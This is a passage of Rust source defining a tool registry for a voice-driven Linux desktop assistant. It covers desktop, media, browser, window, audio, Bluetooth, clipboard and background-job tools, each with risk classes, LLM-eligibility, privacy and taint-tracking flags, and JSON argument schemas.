        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Mute, unmute, or toggle speaker mute.",
        schema: || json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": ["toggle", "mute", "unmute"],
                    "description": "Default 'toggle'."
                }
            },
            "required": []
        }),
        validate: validate_volume_mute_toggle_dry_run,
    },
    registry_entry! {
        name: "mic_mute_toggle",
        risk: RiskClass::ExplicitOnly,
        llm_eligible: false,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Mute, unmute or explicitly toggle the default microphone.",
        schema: || json!({
            "type":"object",
            "properties": {"action":{"type":"string","enum":["mute","unmute","toggle"]}},
            "required":["action"]
        }),
        validate: validate_mic_mute_dry_run,
    },
    registry_entry! {
        name: "brightness_adjust",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Adjust display brightness.",
        schema: || json!({
            "type": "object",
            "properties": {
                "value": {
                    "type": "string",
                    "description": "'+N%', 'N%-', or 'N%'."
                }
            },
            "required": ["value"]
        }),
        validate: validate_brightness_adjust_dry_run,
    },
    registry_entry! {
        name: "media_control",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Control MPRIS media playback. Pass 'player' (e.g. 'spotify') whenever the user names a specific media app.",
        schema: || json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": ["play_pause", "next", "previous", "play", "pause"],
                    "description": "Playback command."
                },
                "player": {
                    "type": "string",
                    "description": "Optional target MPRIS player name (e.g. 'spotify', 'vlc', 'mpv', 'brave'). Omit to control the active player."
                }
            },
            "required": ["action"]
        }),
        validate: validate_media_control_dry_run,
    },
    registry_entry! {
        name: "nightlight_toggle",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Set nightlight on or off. Toggle only if explicitly requested.",
        schema: setting_params,
        validate: validate_setting_dry_run,
    },
    registry_entry! {
        name: "dnd_toggle",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Set Do Not Disturb on or off. Toggle only if explicitly requested.",
        schema: setting_params,
        validate: validate_setting_dry_run,
    },
    registry_entry! {
        name: "theme_set",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Set Omarchy desktop theme.",
        schema: || json!({
            "type": "object",
            "properties": {
                "theme_name": {
                    "type": "string",
                    "description": "Installed theme name."
                }
            },
            "required": ["theme_name"]
        }),
        validate: validate_theme_set_dry_run,
    },
    registry_entry! {
        name: "reminder_set",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Set desktop reminder in N minutes.",
        schema: || json!({
            "type": "object",
            "properties": {
                "minutes": {
                    "type": "integer",
                    "description": "1-1440.",
                    "minimum": 1,
                    "maximum": 1440
                },
                "message": {
                    "type": "string",
                    "description": "Reminder text."
                }
            },
            "required": ["minutes", "message"]
        }),
        validate: validate_reminder_set_dry_run,
    },
    registry_entry! {
        name: "reminder_list",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: true,
        allowed_under_job_output_taint: true,
        description: "List active reminders.",
        schema: empty_params,
        dry_run_msg: "Dry-run: listed reminders.",
    },
    registry_entry! {
        name: "screenshot_take",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Save screenshot.",
        schema: || json!({
            "type": "object",
            "properties": {
                "mode": {
                    "type": "string",
                    "enum": ["fullscreen", "windows", "region"],
                    "description": "Capture mode."
                }
            },
            "required": ["mode"]
        }),
        validate: validate_screenshot_take_dry_run,
    },
    registry_entry! {
        name: "launch_app",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Launch desktop app.",
        schema: || json!({
            "type": "object",
            "properties": {
                "app": {
                    "type": "string",
                    "enum": ["browser", "terminal", "files", "spotify", "editor"],
                    "description": "App key."
                }
            },
            "required": ["app"]
        }),
        validate: validate_launch_app_dry_run,
    },
    registry_entry! {
        name: "project_open",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Open a named local project folder. Pass the spoken name, including any spelled letters. Orca resolves configured aliases locally.",
        schema: || json!({"type":"object","properties":{"name":{"type":"string"}},"required":["name"]}),
        validate: validate_project_open_dry_run,
    },
    registry_entry! {
        name: "open_url",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Open http/https URL in default browser.",
        schema: || json!({
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "http/https URL."
                }
            },
            "required": ["url"]
        }),
        validate: validate_open_url_dry_run,
    },
    registry_entry! {
        name: "system_lock",
        risk: RiskClass::ExplicitOnly,
        llm_eligible: false,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Lock screen.",
        schema: empty_params,
        dry_run_msg: "Dry-run: locked the screen.",
    },
    registry_entry! {
        name: "get_desktop_status",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: true,
        allowed_under_job_output_taint: true,
        description: "Get window, workspace, CPU, memory, network, power, battery.",
        schema: || json!({
            "type": "object",
            "properties": {
                "section": {
                    "type": "string",
                    "enum": ["all", "battery"],
                    "description": "'all' or 'battery'."
                }
            },
            "required": []
        }),
        validate: validate_get_desktop_status_dry_run,
    },
    registry_entry! {
        name: "read_clipboard",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Desktop,
        tainting: true,
        taint_rule: ToolTaintRule::StaticOnOk(TaintFlags::CLIPBOARD),
        batch_isolation: BatchIsolation::SameToolOnly,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Read clipboard text (<=4 KB).",
        schema: empty_params,
        dry_run_msg: "Dry-run: read clipboard.",
    },
    registry_entry! {
        name: "delegate_task",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Job,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Start async background agent job for coding, debugging, edits, Omarchy tweaks, or research.",
        schema: || json!({
            "type": "object",
            "properties": {
                "goal": {
                    "type": "string",
                    "description": "Clear task goal."
                },
                "workdir": {
                    "type": "string",
                    "description": "Optional project directory under ~/Work (keep leading '~/' verbatim or pass the project folder name; omit to default to ~/Work)."
                },
                "mode": {
                    "type": "string",
                    "enum": ["plan", "execute"],
                    "description": "'plan' (read-only) or 'execute' (edits, only if asked)."
                },
                "effort": {
                    "type": "string",
                    "enum": ["low", "medium", "high"],
                    "description": "Reasoning effort (default 'medium')."
                },
                "harness": {
                    "type": "string",
                    "enum": ["auto", "agy", "claude", "codex"],
                    "description": "Execution harness: 'auto' (quota-aware default), 'agy', 'claude', or 'codex'."
                }
            },
            "required": ["goal"]
        }),
        validate: validate_delegate_task_dry_run,
    },
    registry_entry! {
        name: "get_job_details",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Job,
        tainting: true,
        taint_rule: ToolTaintRule::StaticOnOk(TaintFlags::JOB_OUTPUT),
        batch_isolation: BatchIsolation::JobDetails,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: true,
        description: "Read status, summary, steps, and output of a delegated job (defaults to latest).",
        schema: || json!({
            "type": "object",
            "properties": {
                "job_id": {
                    "type": "string",
                    "description": "Optional job ID or prefix; omit for latest."
                }
            },
            "required": []
        }),
        dry_run_msg: "Dry-run: fetched background job details.",
    },
    registry_entry! {
        name: "control_job",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Job,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Cancel a running job, open it in a terminal, or send a follow-up.",
        schema: || json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": ["cancel", "open_terminal", "send_followup"],
                    "description": "Control action."
                },
                "job_id": {
                    "type": "string",
                    "description": "Optional job ID or prefix."
                },
                "message": {
                    "type": "string",
                    "description": "Follow-up instruction (required for send_followup)."
                }
            },
            "required": ["action"]
        }),
        validate: validate_control_job_dry_run,
    },
    registry_entry! {
        name: "browser_list_tabs",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Browser,
        tainting: true,
        taint_rule: ToolTaintRule::BrowserContent,
        batch_isolation: BatchIsolation::Browser,
        browser_content: true,
        allowed_under_browser_taint: true,
        allowed_under_job_output_taint: false,
        description: "List open tabs in the connected browser window.",
        schema: empty_params,
        dry_run_msg: "Dry-run: listed browser tabs.",
    },
    registry_entry! {
        name: "browser_read_page",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Browser,
        tainting: true,
        taint_rule: ToolTaintRule::BrowserContent,
        batch_isolation: BatchIsolation::Browser,
        browser_content: true,
        allowed_under_browser_taint: true,
        allowed_under_job_output_taint: false,
        description: "Read visible text and title from the active browser tab for pure read-only summarization (wrapped as untrusted web content). Do NOT call browser_read_page before browser_act: reading first triggers content-taint gating — for clicking, typing, filling forms, navigating within a site, or looking up status, call browser_act directly.",
        schema: || json!({
            "type": "object",
            "properties": {
                "tab_id": {
                    "type": "integer",
                    "description": "Optional tab ID; omit for active tab."
                }
            },
            "required": []
        }),
        dry_run_msg: "Dry-run: read active browser page.",
    },
    registry_entry! {
        name: "browser_navigate",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Browser,
        tainting: true,
        taint_rule: ToolTaintRule::BrowserNav,
        batch_isolation: BatchIsolation::Browser,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Navigate the active browser tab to an http/https URL.",
        schema: || json!({
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "http/https URL to navigate to."
                },
                "tab_id": {
                    "type": "integer",
                    "description": "Optional tab ID; omit for active tab."
                }
            },
            "required": ["url"]
        }),
        validate: validate_browser_navigate_dry_run,
    },
    registry_entry! {
        name: "browser_act",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Browser,
        tainting: true,
        taint_rule: ToolTaintRule::BrowserAct,
        batch_isolation: BatchIsolation::Browser,
        browser_content: true,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Perform multi-step interactive web actions (open/navigate start_url, click, type, fill forms, look up status, select, smooth scroll) in the browser toward a user goal. Call browser_act DIRECTLY without calling browser_read_page first — browser_act reads the page itself inside its injection-guarded loop, whereas calling browser_read_page first triggers content-taint gating.",
        schema: || json!({
            "type": "object",
            "properties": {
                "goal": {
                    "type": "string",
                    "description": "Clear description of the browser action to perform."
                },
                "start_url": {
                    "type": "string",
                    "description": "Optional http/https URL to open or switch to first before running multi-step browser actions (must be user-mentioned, active tab's origin, or allowlisted; omit when acting on the currently open tab)."
                },
                "new_tab": {
                    "type": "boolean",
                    "description": "Optional boolean (default false). Set true when the user explicitly asks to open or perform the action in a new tab (requires start_url; skips reusing an existing tab)."
                },
                "tab_id": {
                    "type": "integer",
                    "description": "Optional tab ID; omit for active tab."
                }
            },
            "required": ["goal"]
        }),
        validate: validate_browser_act_dry_run,
    },
    registry_entry! {
        name: "browser_badges",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Browser,
        tainting: true,
        taint_rule: ToolTaintRule::BrowserBadges,
        batch_isolation: BatchIsolation::Browser,
        browser_content: true,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Show, hide, or click numbered voice badges overlaid on interactive elements in the active browser tab.",
        schema: || json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": ["show", "hide", "click"],
                    "description": "Badge overlay command."
                },
                "num": {
                    "type": "integer",
                    "minimum": 1,
                    "maximum": 200,
                    "description": "Badge number to click (required when action is 'click')."
                },
                "tab_id": {
                    "type": "integer",
                    "description": "Optional tab ID; omit for active tab."
                }
            },
            "required": ["action"]
        }),
        validate: validate_browser_badges_dry_run,
    },
    registry_entry! {
        name: "browser_copy_page",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Browser,
        tainting: true,
        taint_rule: ToolTaintRule::BrowserContent,
        batch_isolation: BatchIsolation::Browser,
        browser_content: true,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Extract the full readable text of the active browser page and copy it directly to the Wayland clipboard.",
        schema: || json!({
            "type": "object",
            "properties": {
                "tab_id": {
                    "type": "integer",
                    "description": "Optional tab ID; omit for active tab."
                }
            },
            "required": []
        }),
        dry_run_msg: "Dry-run: copied browser page text to clipboard.",
    },
    registry_entry! {
        name: "browser_switch_tab",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Browser,
        tainting: true,
        taint_rule: ToolTaintRule::BrowserNav,
        batch_isolation: BatchIsolation::Browser,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Switch directly to an open browser tab by tab_id or case-insensitive title/URL query (e.g. 'spotify', 'youtube', 'github') and focus the browser window.",
        schema: || json!({
            "type": "object",
            "properties": {
                "tab_id": {
                    "type": "integer",
                    "description": "Optional exact tab ID to focus."
                },
                "query": {
                    "type": "string",
                    "description": "Case-insensitive substring matching an open tab's title or URL."
                }
            },
            "required": []
        }),
        validate: validate_browser_switch_tab_dry_run,
    },
    registry_entry! {
        name: "browser_media",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Browser,
        tainting: true,
        taint_rule: ToolTaintRule::BrowserContent,
        batch_isolation: BatchIsolation::Browser,
        browser_content: true,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Control an in-browser video or audio player. For YouTube or video fullscreen use action='fullscreen', 'exit_fullscreen' or 'toggle_fullscreen' directly without a status probe, browser_act or window_toggle_fullscreen. Set tab_query='youtube' for YouTube. Also handles player volume, mute, play, pause, seek, speed and status.",
        schema: || json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": [
                        "volume_set",
                        "volume_adjust",
                        "mute",
                        "unmute",
                        "toggle_mute",
                        "play",
                        "pause",
                        "toggle_play",
                        "fullscreen",
                        "exit_fullscreen",
                        "toggle_fullscreen",
                        "seek_relative",
                        "speed",
                        "status"
                    ],
                    "description": "In-page media player control action."
                },
                "value": {
                    "type": "number",
                    "description": "Optional numeric argument: 0..100 for volume_set, signed delta % for volume_adjust, signed seconds for seek_relative, or 0.25..4.0 for speed."
                },
                "tab_query": {
                    "type": "string",
                    "description": "Optional site or tab query (e.g. 'youtube', 'spotify', 'twitch') to target a specific media tab even when unfocused."
                },
                "tab_id": {
                    "type": "integer",
                    "description": "Optional exact tab ID; omit to target the active or audible media tab."
                }
            },
            "required": ["action"]
        }),
        validate: validate_browser_media_dry_run,
    },
    registry_entry! {
        name: "browser_tab_control",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Browser,
        tainting: true,
        taint_rule: ToolTaintRule::BrowserContent,
        batch_isolation: BatchIsolation::Browser,
        browser_content: true,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Control browser tab lifecycle & history: close_tab, go_back, go_forward, reload_tab, duplicate_tab, pin_tab, unpin_tab, mute_tab, or unmute_tab. Pass tab_query (e.g. 'youtube', 'twitter') to target a named tab. Pinned tabs refuse close_tab unless force_pinned=true after explicit user confirmation.",
        schema: || json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": [
                        "close_tab",
                        "go_back",
                        "go_forward",
                        "reload_tab",
                        "duplicate_tab",
                        "pin_tab",
                        "unpin_tab",
                        "mute_tab",
                        "unmute_tab"
                    ],
                    "description": "Browser tab action."
                },
                "tab_id": {
                    "type": "integer",
                    "description": "Optional exact positive tab ID."
                },
                "tab_query": {
                    "type": "string",
                    "description": "Optional site/title query (e.g. 'youtube', 'twitter', 'github') to match an open tab."
                },
                "force_pinned": {
                    "type": "boolean",
                    "description": "Default false. Set true ONLY after the user explicitly confirms closing a pinned tab."
                },
                "bypass_cache": {
                    "type": "boolean",
                    "description": "Default false. Set true for hard reload on reload_tab."
                }
            },
            "required": ["action"]
        }),
        validate: validate_browser_tab_control_dry_run,
    },
    registry_entry! {
        name: "monitor_control",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Inspect and configure Hyprland monitors: list connected displays, swap monitor sides, arrange left/right/above/below, adjust HiDPI scaling, mirror displays, toggle internal laptop screen, or focus a monitor (never use monitor_control focus to move a window — use window_arrange move_to_monitor instead).",
        schema: || json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": ["list", "swap_sides", "arrange", "scale", "mirror", "internal", "focus"],
                    "description": "Monitor action."
                },
                "direction": {
                    "type": "string",
                    "description": "For arrange: 'swap', 'left_to_right', 'right_to_left', 'left', 'right', 'above', or 'below'. For focus (alternative to monitor): 'external', 'internal', 'laptop', 'primary', 'secondary', 'center', 'left', 'right', 'up', 'down', 'next', 'prev', or connector name (e.g. 'DP-3')."
                },
                "monitor": {
                    "type": "string",
                    "description": "Target display for focus/arrange/scale/internal: 'external', 'internal', 'laptop', 'primary', 'secondary', 'center', 'left', 'right', 'next', 'prev', 'focused', or connector (e.g. 'DP-3', 'eDP-1')."
                },
                "relative_to": {
                    "type": "string",
                    "description": "Optional anchor display: 'internal', 'external', 'focused', or connector."
                },
                "value": {
                    "type": "string",
                    "description": "For scale: 'up', 'down', or numeric scale factor '0.5'..'4.0' (e.g. '1.5')."
                },
                "state": {
                    "type": "string",
                    "enum": ["on", "off", "toggle"],
                    "description": "For mirror or internal: 'on', 'off', or 'toggle'."
                }
            },
            "required": ["action"]
        }),
        validate: validate_monitor_control_args,
    },
    registry_entry! {
        name: "window_arrange",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Arrange Hyprland windows: tile two open apps side by side (tile_pair), gather all windows to one workspace (gather_all), move the active window or a named app to another monitor (move_to_monitor), move a named app to a workspace or monitor (move_app), move/swap active window directionally, set floating/tiled idempotently (set_floating/set_tiled) or toggle_floating, pop out, toggle gaps, minimize, or resize.",
        schema: || json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": [
                        "tile_pair",
                        "gather_all",
                        "move_to_monitor",
                        "move_app",
                        "move_dir",
                        "swap_dir",
                        "set_floating",
                        "set_tiled",
                        "toggle_floating",
                        "pop_out",
                        "toggle_gaps",
                        "minimize",
                        "resize"
                    ],
                    "description": "Window arrangement action."
                },
                "app_a": {
                    "type": "string",
                    "description": "First open app/alias for tile_pair (e.g. 'brave', 'browser')."
                },
                "app_b": {
                    "type": "string",
                    "description": "Second open app/alias for tile_pair (e.g. 'ghostty', 'terminal')."
                },
                "app_name": {
                    "type": "string",
                    "description": "Target open app/alias for move_app (required) or move_to_monitor (optional — omit to move the currently active window)."
                },
                "monitor": {
                    "type": "string",
                    "description": "Target display for move_to_monitor (required) or move_app (in place of workspace): 'external', 'internal', 'laptop', 'primary', 'secondary', 'center', 'left', 'right', 'next', 'prev', 'other', or connector (e.g. 'DP-3')."
                },
                "follow": {
                    "type": "boolean",
                    "description": "For move_to_monitor: whether to move keyboard focus to the destination monitor (default true)."
                },
                "workspace": {
                    "type": "integer",
                    "minimum": 1,
                    "maximum": 100,
                    "description": "Target workspace 1-100 (for move_app when monitor is omitted; optional for tile_pair/gather_all)."
                },
                "direction": {
                    "type": "string",
                    "description": "For move_dir/swap_dir: 'left', 'right', 'up', 'down'. For resize: 'wider', 'narrower', 'taller', 'shorter'."
                },
                "pixels": {
                    "type": "integer",
                    "minimum": 40,
                    "maximum": 600,
                    "description": "Optional resize delta in pixels (default 160)."
                }
            },
            "required": ["action"]
        }),
        validate: validate_window_arrange_args,
    },
    registry_entry! {
        name: "audio_device",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "List or switch PipeWire audio outputs (AirPods, headphones, speakers, HDMI, USB) and microphone inputs.",
        schema: || json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": ["list", "switch_next", "set_output", "switch_input"],
                    "description": "Audio device action."
                },
                "device": {
                    "type": "string",
                    "description": "Device name or alias (e.g. 'airpods', 'headphones', 'speakers', 'hdmi'); required for set_output, optional for switch_input."
                }
            },
            "required": ["action"]
        }),
        validate: validate_audio_device_args,
    },
    registry_entry! {
        name: "bluetooth_control",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Desktop,
        tainting: true,
        taint_rule: ToolTaintRule::BluetoothControl,
        batch_isolation: BatchIsolation::BluetoothConditional,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Check Bluetooth status, toggle power, list paired devices, or connect/disconnect a Bluetooth device by name or MAC.",
        schema: || json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": ["status", "power_on", "power_off", "power_toggle", "list", "connect", "disconnect"],
                    "description": "Bluetooth action."
                },
                "device": {
                    "type": "string",
                    "description": "Paired device name or MAC address (required for connect/disconnect)."
                }
            },
            "required": ["action"]
        }),
        validate: validate_bluetooth_control_args,
    },
    registry_entry! {
        name: "omarchy_utility",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Run everyday Omarchy desktop utilities: screen recording (start/stop/toggle), next wallpaper, power profile (status/power-saver/balanced/performance), local weather, network status, keyboard backlight brightness, or clear reminders.",
        schema: || json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": [
                        "screenrecord",
                        "wallpaper_next",
                        "power_profile",
                        "weather",
                        "network_status",
                        "keyboard_brightness",
                        "reminder_clear"
                    ],
                    "description": "Utility action."
                },
                "mode": {
                    "type": "string",
                    "enum": ["toggle", "start", "stop"],
                    "description": "Mode for screenrecord (default 'toggle')."
                },
                "with_desktop_audio": {
                    "type": "boolean",
                    "description": "Include desktop audio for screenrecord."
                },
                "with_microphone_audio": {
                    "type": "boolean",
                    "description": "Include microphone audio for screenrecord."
                },
                "profile": {
                    "type": "string",
                    "enum": ["status", "power-saver", "balanced", "performance"],
                    "description": "Target profile or 'status' for power_profile."
                },
                "value": {
                    "type": "string",
                    "description": "For keyboard_brightness: 'up', 'down', 'off', 'restore', 'cycle', or '0%'..'100%'."
                }
            },
            "required": ["action"]
        }),
        validate: validate_omarchy_utility_non_suspend,
    },
    registry_entry! {
        name: "system_suspend",
        risk: RiskClass::ExplicitOnly,
        llm_eligible: false,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Suspend the computer (explicit Tier-0 voice command only).",
        schema: empty_params,
        dry_run_msg: "Dry-run: suspended the system.",
    },
    registry_entry! {
        name: "write_clipboard",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Copy plain UTF-8 text (e.g. a snippet, command, or answer requested by the user) to the Wayland clipboard.",
        schema: || json!({
            "type": "object",
            "properties": {
                "text": {
                    "type": "string",
                    "description": "Plain text to copy to clipboard (<= 64 KiB)."
                }
            },
            "required": ["text"]
        }),
        validate: validate_write_clipboard_args,
    },
    registry_entry! {
        name: "system_inspect",
        risk: RiskClass::ReadOnly,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: true,
        backend: ToolBackend::Desktop,
        tainting: true,
        taint_rule: ToolTaintRule::StaticOnOk(TaintFlags::LOCAL_CONTENT),
        batch_isolation: BatchIsolation::SameToolOnly,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Run read-only engineer diagnostics: top CPU/memory processes, listening ports, git status/log for a ~/Work project, failed systemd services, or recent files.",
        schema: || json!({
            "type": "object",
            "properties": {
                "probe": {
                    "type": "string",
                    "enum": [
                        "top_processes",
                        "listening_ports",
                        "git_status",
                        "git_log",
                        "failed_services",
